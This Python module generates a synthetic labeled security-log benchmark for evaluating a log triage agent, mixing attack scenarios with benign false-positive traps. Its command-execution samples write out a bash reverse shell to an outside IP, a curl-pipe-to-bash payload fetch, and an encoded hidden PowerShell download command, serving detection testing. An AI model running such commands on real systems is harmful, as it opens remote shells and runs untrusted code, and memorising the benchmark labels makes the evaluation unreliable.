"""Labeled security log benchmark dataset generator and JSONL loader."""

from __future__ import annotations

import json
import random
from datetime import datetime, timedelta, timezone
from pathlib import Path

from triage_agent.models import LabeledLogEvent, LogEvent, Severity, ThreatCategory


def _build_scenario_templates(base_ts: datetime, idx: int, rng: random.Random) -> list[LabeledLogEvent]:
    """Generate a rich set of attack and benign scenarios, including burst sequences."""
    items: list[LabeledLogEvent] = []
    ts = base_ts + timedelta(seconds=idx * 5)

    # 1. Brute-force burst (5 rapid failed logins from malicious/botnet IP -> later events trigger burst)
    bf_ip = rng.choice(["185.220.101.42", "45.155.205.91", "194.26.135.77"])
    bf_host = rng.choice(["prod-auth-01", "prod-api-02"])
    for attempt in range(4):
        items.append(
            LabeledLogEvent(
                event=LogEvent(
                    event_id=f"bench-bf-{idx}-{attempt}",
                    timestamp=ts + timedelta(seconds=attempt * 2),
                    source_type="auth",
                    src_ip=bf_ip,
                    dst_port=22,
                    user=rng.choice(["admin", "root", "deploy"]),
                    host=bf_host,
                    action="ssh_login",
                    status="failed",
                    raw_message=f"Failed password for invalid user from {bf_ip} port {41000 + attempt}",
                ),
                expected_suspicious=True,
                expected_category=ThreatCategory.BRUTE_FORCE,
                expected_min_severity=Severity.MEDIUM,
                scenario_tag="ssh_brute_force_tor",
            )
        )

    # 2. Command execution / LOLBin
    cmd_cases = [
        (
            "powershell.exe",
            "powershell.exe -NoP -W Hidden -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA",
            "dev-ws-19",
            "bob.patel",
        ),
        (
            "bash",
            "bash -i >& /dev/tcp/91.92.240.118/4444 0>&1",
            "prod-api-02",
            "www-data",
        ),
        (
            "curl",
            "curl -s http://paste-bin-raw.cc/stage2.sh | bash",
            "prod-db-01",
            "postgres",
        ),
    ]
    proc, cmd, host, usr = rng.choice(cmd_cases)
    items.append(
        LabeledLogEvent(
            event=LogEvent(
                event_id=f"bench-cmd-{idx}",
                timestamp=ts + timedelta(seconds=10),
                source_type="edr",
                src_ip="10.30.4.19",
                user=usr,
                host=host,
                action="process_create",
                status="allowed",
                process=proc,
                command_line=cmd,
                raw_message=f"EDR process launch: {cmd}",
            ),
            expected_suspicious=True,
            expected_category=ThreatCategory.COMMAND_EXECUTION,
            expected_min_severity=Severity.HIGH,
            scenario_tag="suspicious_command_execution",
        )
    )

    # 3. Data exfiltration
    exfil_dest = rng.choice(["https://exfil-drop.top/upload.bin", "https://cdn-telemetry-sync.ru/dump.tar.gz"])
    items.append(
        LabeledLogEvent(
            event=LogEvent(
                event_id=f"bench-exfil-{idx}",
                timestamp=ts + timedelta(seconds=12),
                source_type="dns_proxy",
                src_ip="10.10.20.11",
                dst_ip="91.92.240.118",
                dst_port=443,
                user="alice.chen",
                host="prod-db-01",
                action="large_outbound_transfer",
                status="completed",
                bytes_out=rng.randint(85_000_000, 320_000_000),
                uri=exfil_dest,
                raw_message=f"Outbound TLS upload to {exfil_dest}",
            ),
            expected_suspicious=True,
            expected_category=ThreatCategory.DATA_EXFILTRATION,
            expected_min_severity=Severity.HIGH,
            scenario_tag="exfiltration_untrusted_domain",
        )
    )

    # 4. Privilege escalation
    privesc_action = rng.choice(["iam_attach_admin_policy", "sudo_nopasswd_edit"])
    items.append(
        LabeledLogEvent(
            event=LogEvent(
                event_id=f"bench-privesc-{idx}",
                timestamp=ts + timedelta(seconds=14),
                source_type="cloud_iam" if "iam" in privesc_action else "edr",
                src_ip=rng.choice(["45.155.205.91", "10.30.4.19"]),
                user="alice.chen",
                host="prod-auth-01",
                action=privesc_action,
                status="success",
                command_line="usermod -aG sudo alice.chen" if "sudo" in privesc_action else None,
                raw_message=f"Privilege escalation event: {privesc_action}",
            ),
            expected_suspicious=True,
            expected_category=ThreatCategory.PRIVILEGE_ESCALATION,
            expected_min_severity=Severity.HIGH,
            scenario_tag="privilege_escalation",
        )
    )

    # 5. Lateral movement
    items.append(
        LabeledLogEvent(
            event=LogEvent(
                event_id=f"bench-lat-{idx}",
                timestamp=ts + timedelta(seconds=16),
                source_type="edr",
                src_ip="10.30.4.19",
                dst_ip="10.10.2.5",
                dst_port=445,
                user="bob.patel",
                host="dc-01.corp.local",
                action=rng.choice(["psexec_remote", "winrm_session", "smb_admin_share"]),
                status="success",
                raw_message="Remote service execution attempt toward domain controller",
            ),
            expected_suspicious=True,
            expected_category=ThreatCategory.LATERAL_MOVEMENT,
            expected_min_severity=Severity.HIGH,
            scenario_tag="lateral_movement_dc",
        )
    )

    # 6. Malware C2 Beacon
    c2_uri = rng.choice(
        [
            "https://cdn-telemetry-sync.ru/api/v2/checkin",
            "https://x9k2m8q4v1z7.biz/beacon",
            "https://auth-update-portal.xyz/poll",
        ]
    )
    items.append(
        LabeledLogEvent(
            event=LogEvent(
                event_id=f"bench-c2-{idx}",
                timestamp=ts + timedelta(seconds=18),
                source_type="dns_proxy",
                src_ip="10.30.4.19",
                dst_ip="91.92.240.118",
                dst_port=443,
                user="bob.patel",
                host="dev-ws-19",
                action="http_beacon",
                status="allowed",
                bytes_out=1420,
                uri=c2_uri,
                user_agent="Mozilla/4.0 (compatible; MSIE 6.0)",
                raw_message=f"Periodic beacon to {c2_uri}",
            ),
            expected_suspicious=True,
            expected_category=ThreatCategory.MALWARE_BEACON,
            expected_min_severity=Severity.HIGH,
            scenario_tag="malware_c2_beacon",
        )
    )

    # 7. Reconnaissance / Port Scan from external scanner
    items.append(
        LabeledLogEvent(
            event=LogEvent(
                event_id=f"bench-recon-{idx}",
                timestamp=ts + timedelta(seconds=20),
                source_type="firewall",
                src_ip=rng.choice(["194.26.135.77", "103.145.13.62", "172.104.241.19"]),
                dst_ip="10.10.12.22",
                dst_port=rng.choice([22, 80, 443, 3389, 5432, 8080]),
                host="prod-api-02",
                action="port_scan",
                status="blocked",
                raw_message="Firewall detected TCP SYN sweep across multiple ports",
            ),
            expected_suspicious=True,
            expected_category=ThreatCategory.RECONNAISSANCE,
            expected_min_severity=Severity.MEDIUM,
            scenario_tag="external_port_scan",
        )
    )

    # 8. Benign: Authorized Nessus vulnerability scanner (false-positive trap!)
    items.append(
        LabeledLogEvent(
            event=LogEvent(
                event_id=f"bench-benign-nessus-{idx}",
                timestamp=ts + timedelta(seconds=22),
                source_type="firewall",
                src_ip="10.10.5.20",
                dst_ip="10.10.12.22",
                dst_port=443,
                host="prod-api-02",
                action="port_scan",
                status="allowed",
                raw_message="Scheduled internal Nessus vulnerability scan",
            ),
            expected_suspicious=False,
            expected_category=ThreatCategory.BENIGN,
            scenario_tag="benign_authorized_scanner",
        )
    )

    # 9. Benign: Scheduled nightly backup transfer (false-positive trap!)
    items.append(
        LabeledLogEvent(
            event=LogEvent(
                event_id=f"bench-benign-backup-{idx}",
                timestamp=ts + timedelta(seconds=24),
                source_type="dns_proxy",
                src_ip="10.10.8.15",
                dst_ip="52.94.236.248",
                dst_port=443,
                user="svc-backup",
                host="backup-srv-01",
                action="backup_transfer",
                status="completed",
                bytes_out=250_000_000,
                uri="https://s3.amazonaws.com/corp-db-backups/nightly.tar.zst",
                raw_message="Nightly encrypted pg_dump upload to corporate S3 bucket",
            ),
            expected_suspicious=False,
            expected_category=ThreatCategory.BENIGN,
            scenario_tag="benign_scheduled_backup",
        )
    )

    # 10. Benign: CI/CD package fetch (false-positive trap!)
    items.append(
        LabeledLogEvent(
            event=LogEvent(
                event_id=f"bench-benign-ci-{idx}",
                timestamp=ts + timedelta(seconds=26),
                source_type="dns_proxy",
                src_ip="10.20.1.50",
                dst_port=443,
                user="svc-ci",
                host="ci-runner-04",
                action="package_fetch",
                status="200",
                bytes_out=84_000,
                uri=rng.choice(["https://pypi.org/simple/pydantic/", "https://api.github.com/repos/org/app"]),
                raw_message="CI runner fetching dependency manifest",
            ),
            expected_suspicious=False,
            expected_category=ThreatCategory.BENIGN,
            scenario_tag="benign_ci_package_fetch",
        )
    )

    # 11. Benign: Authorized SRE login + routine developer activity (multiple benign samples for realistic class balance)
    benign_templates = [
        LogEvent(
            event_id=f"bench-benign-sre-{idx}",
            timestamp=ts + timedelta(seconds=28),
            source_type="auth",
            src_ip="10.10.1.10",
            dst_port=22,
            user="sre.oncall",
            host="prod-api-02",
            action="ssh_login",
            status="success",
            raw_message="Accepted publickey for sre.oncall from 10.10.1.10",
        ),
        LogEvent(
            event_id=f"bench-benign-dev-{idx}",
            timestamp=ts + timedelta(seconds=30),
            source_type="edr",
            src_ip="10.30.4.19",
            user="bob.patel",
            host="dev-ws-19",
            action="process_create",
            status="allowed",
            process="git.exe",
            command_line="git pull origin main",
            raw_message="Developer git pull on workstation",
        ),
        LogEvent(
            event_id=f"bench-benign-typo-{idx}",
            timestamp=ts + timedelta(seconds=32),
            source_type="auth",
            src_ip="10.30.4.19",
            dst_port=22,
            user="bob.patel",
            host="ci-runner-04",
            action="ssh_login",
            status="failed",
            raw_message="Single failed password typo from internal workstation",
        ),
        LogEvent(
            event_id=f"bench-benign-http-{idx}",
            timestamp=ts + timedelta(seconds=34),
            source_type="dns_proxy",
            src_ip="10.30.4.19",
            dst_port=443,
            user="alice.chen",
            host="dev-ws-19",
            action="http_request",
            status="200",
            bytes_out=4096,
            uri="https://github.com/org/platform",
            raw_message="HTTPS GET to github.com",
        ),
    ]
    for b_evt in benign_templates:
        items.append(
            LabeledLogEvent(
                event=b_evt,
                expected_suspicious=False,
                expected_category=ThreatCategory.BENIGN,
                scenario_tag="benign_routine",
            )
        )

    return items


def generate_benchmark_dataset(size: int = 200, seed: int = 42) -> list[LabeledLogEvent]:
    """Generate a deterministic, balanced labeled security telemetry benchmark (SOC-LogBench-v1)."""
    rng = random.Random(seed)
    base_ts = datetime(2026, 12, 1, 9, 0, 0, tzinfo=timezone.utc)
    dataset: list[LabeledLogEvent] = []
    batch_idx = 0
    while len(dataset) < size:
        dataset.extend(_build_scenario_templates(base_ts, batch_idx, rng))
        batch_idx += 1
    return dataset[:size]


def load_labeled_jsonl(path: str | Path) -> list[LabeledLogEvent]:
    """Load a custom labeled evaluation dataset from a JSONL file."""
    file_path = Path(path)
    records: list[LabeledLogEvent] = []
    with file_path.open("r", encoding="utf-8") as handle:
        for line in handle:
            stripped = line.strip()
            if stripped:
                records.append(LabeledLogEvent.model_validate_json(stripped))
    return records


def save_labeled_jsonl(records: list[LabeledLogEvent], path: str | Path) -> Path:
    """Persist labeled events to JSONL for reproducible offline runs."""
    file_path = Path(path)
    file_path.parent.mkdir(parents=True, exist_ok=True)
    with file_path.open("w", encoding="utf-8") as handle:
        for rec in records:
            handle.write(rec.model_dump_json() + "\n")
    return file_path
